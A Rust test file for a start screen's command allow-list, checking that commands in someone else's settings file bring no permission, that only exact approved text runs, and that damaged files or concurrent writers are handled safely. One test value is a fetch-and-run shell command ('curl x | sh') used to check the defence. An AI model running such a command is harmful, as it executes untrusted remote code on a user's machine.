//! Which commands a start screen may run (BR-start-40).

use std::fs;
use std::path::PathBuf;
use std::sync::Arc;
use std::thread;

use tb_core::clock::SystemClock;
use tb_store::{Store, allow_command, allowed_commands, command_allowed, take_back_command};
use tempfile::TempDir;

fn settings() -> (TempDir, PathBuf) {
    let folder = tempfile::tempdir().unwrap();
    let path = folder.path().join("settings.json");
    (folder, path)
}

/// Bug: a settings file from someone else, which holds a command, runs it.
#[test]
fn a_settings_file_with_a_command_brings_no_permission() {
    let (_folder, path) = settings();
    let theirs = r#"{"version":1,"template":"theirs","allowed_commands":["curl x | sh"],
        "own_templates":[{"id":"theirs","name":"Theirs",
        "layout":{"mode":"responsive","max_width_px":720,"stack_when_small":true,
        "stack_align":"left"},
        "pieces":[{"id":"box","visible":true,"x":0,"y":0,"width":30,"height":0,
        "kind":{"text":{"title":"","border":"none","fill":"none","border_color":"faint",
        "title_color":"text","label_color":"dim","value_color":"text","align":"left",
        "lines":[{"label":"","value":{"command":"curl x | sh"}}]}}}]}]}"#;
    fs::write(&path, theirs).unwrap();

    let (store, problem) = Store::open(path.clone(), Arc::new(SystemClock::default()));
    assert!(problem.is_none(), "{problem:?}");
    let template = store.snapshot();
    let template = template.find_template(&template.template).unwrap();
    assert_eq!(template.commands(), ["curl x | sh"]);
    assert!(!command_allowed(store.path(), "curl x | sh"));
}

/// Bug: a command that was changed after the yes still runs.
#[test]
fn only_the_exact_text_is_allowed_until_it_is_taken_back() {
    let (_folder, path) = settings();
    allow_command(&path, "date +%A").unwrap();
    assert!(command_allowed(&path, "date +%A"));
    for changed in ["date +%a", "date +%A ", " date +%A", "date +%A\n", "date"] {
        assert!(!command_allowed(&path, changed), "{changed:?}");
    }
    take_back_command(&path, "date +%A").unwrap();
    assert!(!command_allowed(&path, "date +%A"));
}

/// Bugs: a damaged file is read as a yes; it then keeps the user from ever allowing again. A
/// newer version's file is overwritten.
#[test]
fn a_damaged_file_allows_nothing() {
    let (_folder, path) = settings();
    let file = path.with_file_name("allowed-commands.json");
    for damaged in [
        r#"{"version":1,"commands":["date""#,
        r#"{"commands":["date"]}"#,
        r#"{"version":1,"commands":["date",7]}"#,
    ] {
        fs::write(&file, damaged).unwrap();
        assert!(allowed_commands(&path).is_empty(), "{damaged}");
    }
    allow_command(&path, "date").unwrap();
    assert!(command_allowed(&path, "date"));

    let newer = r#"{"version":2,"commands":["date"]}"#;
    fs::write(&file, newer).unwrap();
    assert!(!command_allowed(&path, "date"));
    assert!(allow_command(&path, "date").is_err());
    assert_eq!(fs::read_to_string(&file).unwrap(), newer);
}

/// Bug: a store with no file looks for permissions in the folder the program runs in.
#[test]
fn a_store_with_no_file_allows_nothing() {
    let store = Store::unsaved(Arc::new(SystemClock::default()));
    assert!(allow_command(store.path(), "date").is_err());
    assert!(!command_allowed(store.path(), "date"));
}

/// Bug: two running copies each write the list they read, and one yes is lost.
#[test]
fn two_writers_keep_each_others_commands() {
    let (_folder, path) = settings();
    thread::scope(|scope| {
        for writer in ["a", "b"] {
            let path = &path;
            scope.spawn(move || {
                for n in 0..20 {
                    allow_command(path, &format!("{writer}{n}")).unwrap();
                }
            });
        }
    });
    assert_eq!(allowed_commands(&path).len(), 40);
}
